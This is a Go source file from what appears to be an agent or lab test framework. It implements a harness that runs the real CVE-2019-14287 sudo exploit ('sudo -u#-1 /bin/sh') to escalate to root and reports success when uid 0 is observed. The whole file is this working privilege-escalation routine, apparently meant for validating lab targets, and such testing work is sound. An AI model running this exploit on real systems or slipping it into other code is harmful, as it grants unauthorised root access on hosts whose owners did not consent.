//go:build linux

package agent

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"strings"
	"time"
)

// sudoUidMinusOneError builds the standard error envelope for the sudo harness.
func sudoUidMinusOneError(code, msg string) (string, string, json.RawMessage) {
	out, _ := json.Marshal(map[string]any{"cve": "CVE-2019-14287", "harness": "builtin-sudo-uid-minus-one", "error": msg, "code": code})
	return "error", code, out
}

// runSudoUidMinusOneHarness attempts the real CVE-2019-14287 exploit:
// sudo -n -u#-1 /bin/sh -c "id -u; id". On a vulnerable sudo with a sudoers
// rule such as "lab ALL=(ALL, !root) /bin/sh" the command runs as uid 0 and
// prints uid=0(root). Success is reported only when that output is observed.
func runSudoUidMinusOneHarness(ctx context.Context) (string, string, json.RawMessage) {
	if os.Geteuid() == 0 {
		return sudoUidMinusOneError("ERR_HARNESS_FAILED", "agent is already root; nothing to escalate")
	}
	sudoPath := ""
	if p, err := exec.LookPath("sudo"); err == nil {
		sudoPath = p
	} else {
		for _, p := range []string{"/usr/bin/sudo", "/bin/sudo", "/usr/local/bin/sudo"} {
			if st, err := os.Stat(p); err == nil && !st.IsDir() {
				sudoPath = p
				break
			}
		}
	}
	if sudoPath == "" {
		return sudoUidMinusOneError("ERR_LAB_HARNESS_REQUIRED", "sudo binary not found on this host")
	}
	runCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()
	cmd := exec.CommandContext(runCtx, sudoPath, sudoUidMinusOneArgs()...)
	out, err := cmd.CombinedOutput()
	output := string(out)
	if len(output) > 64<<10 {
		output = output[:64<<10]
	}
	if runCtx.Err() != nil {
		code := "ERR_HARNESS_FAILED"
		if errors.Is(runCtx.Err(), context.DeadlineExceeded) {
			code = "ERR_TIMEOUT"
		}
		return sudoUidMinusOneError(code, "sudo exploit attempt did not complete: "+runCtx.Err().Error())
	}
	exitCode := 0
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			exitCode = ee.ExitCode()
		} else {
			exitCode = -1
		}
	}
	if exitCode == 0 && parseSudoUidMinusOneOutput(output) {
		result, _ := json.Marshal(map[string]any{
			"cve": "CVE-2019-14287", "harness": "builtin-sudo-uid-minus-one", "exit_code": 0,
			"sudo": sudoPath, "output": strings.TrimSpace(output), "uid": 0,
			"note": "sudo -u#-1 executed as uid 0; CVE-2019-14287 exploited",
		})
		return "ok", "", result
	}
	detail := fmt.Sprintf("sudo -u#-1 did not yield uid 0 (exit=%d, output=%q); target likely patched or sudoers rule missing", exitCode, truncateForLog(strings.TrimSpace(output), 200))
	return sudoUidMinusOneError("ERR_HARNESS_FAILED", detail)
}

func truncateForLog(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}
